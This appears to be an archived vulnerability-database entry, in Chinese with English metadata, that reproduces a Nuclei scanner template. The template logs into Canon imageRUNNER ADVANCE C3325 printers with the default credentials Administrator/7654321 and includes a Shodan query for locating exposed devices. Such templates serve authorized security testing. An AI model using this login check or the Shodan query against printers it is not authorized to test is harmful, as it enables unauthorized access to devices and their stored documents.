---
title: 'canon-c3325-default-login: Canon R-ADV C3325 - Default-Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Canon R-ADV C3325
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/canon/canon-c3325-default-login.yaml
biupoc_url: https://poc.biu.life/ti/3iTV2XD-D_mIq5kh_wEL1kLIbBhXBbqh0SMqwwMzMvynn7pEzGhavAYBS2cVCZaWHY595WQAs3ltHPaOhSUtuOBJ3j-u0rFcsg
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/canon/canon-c3325-default-login.yaml
- https://oip.manual.canon/USRMA-0618-zz-CS-enLN/contents/1T0002902253.html
- https://downloads.canon.com/iRADV_C3330i_Manual/contents/1T0002902253.html
- https://www.192-168-1-1-ip.co/router/canon/c3325i/12662/
- https://community.spiceworks.com/t/need-to-obtain-a-default-admin-password-for-a-canon-multifunction-printer/27902
- https://oip.manual.canon/USRMA-0618-zz-CS-enLN/contents/1T0003201364.html
- https://www.usa.canon.com/support/p/imagerunner-advance-c3325i
- https://open-sez.me/default-passwords-canon.html
---

# canon-c3325-default-login: Canon R-ADV C3325 - Default-Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3iTV2XD-D_mIq5kh_wEL1kLIbBhXBbqh0SMqwwMzMvynn7pEzGhavAYBS2cVCZaWHY595WQAs3ltHPaOhSUtuOBJ3j-u0rFcsg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Canon R-ADV C3325
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: canon-c3325-default-login

info:
  name: Canon R-ADV C3325 - Default-Login
  author: ritikchaddha
  severity: high
  reference:
    - https://oip.manual.canon/USRMA-0618-zz-CS-enLN/contents/1T0002902253.html#:~:text=The%20default%20user%20name%20for,in%20order%20to%20increase%20security.
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"c3325"
  tags: canon,c3325,default-login,misconfig,intrusive,vuln

variables:
  username: "Administrator"
  password: "7654321"

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        uri=%2F&user_type_generic=true&deptid={{username}}&password={{password}}

    host-redirects: true
    max-redirects: 2
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "writeln('Log Out"
          - "Remote UI : Portal"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100beac58d23835b1b2f822d1547b67d79ec12a692b29828ba53271e1c92e48bae70220611a44abdab5994653092a675823824ad9d678c7679916396610e31d64c53d18:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_canon-c3325-default-login-canon-r-adv-c3325-default-login.yaml`](../../pocs/2025/2025_canon-c3325-default-login-canon-r-adv-c3325-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/canon/canon-c3325-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/canon/canon-c3325-default-login.yaml
- https://oip.manual.canon/USRMA-0618-zz-CS-enLN/contents/1T0002902253.html
- https://downloads.canon.com/iRADV_C3330i_Manual/contents/1T0002902253.html
- https://www.192-168-1-1-ip.co/router/canon/c3325i/12662/
- https://community.spiceworks.com/t/need-to-obtain-a-default-admin-password-for-a-canon-multifunction-printer/27902
- https://oip.manual.canon/USRMA-0618-zz-CS-enLN/contents/1T0003201364.html
- https://www.usa.canon.com/support/p/imagerunner-advance-c3325i
- https://open-sez.me/default-passwords-canon.html
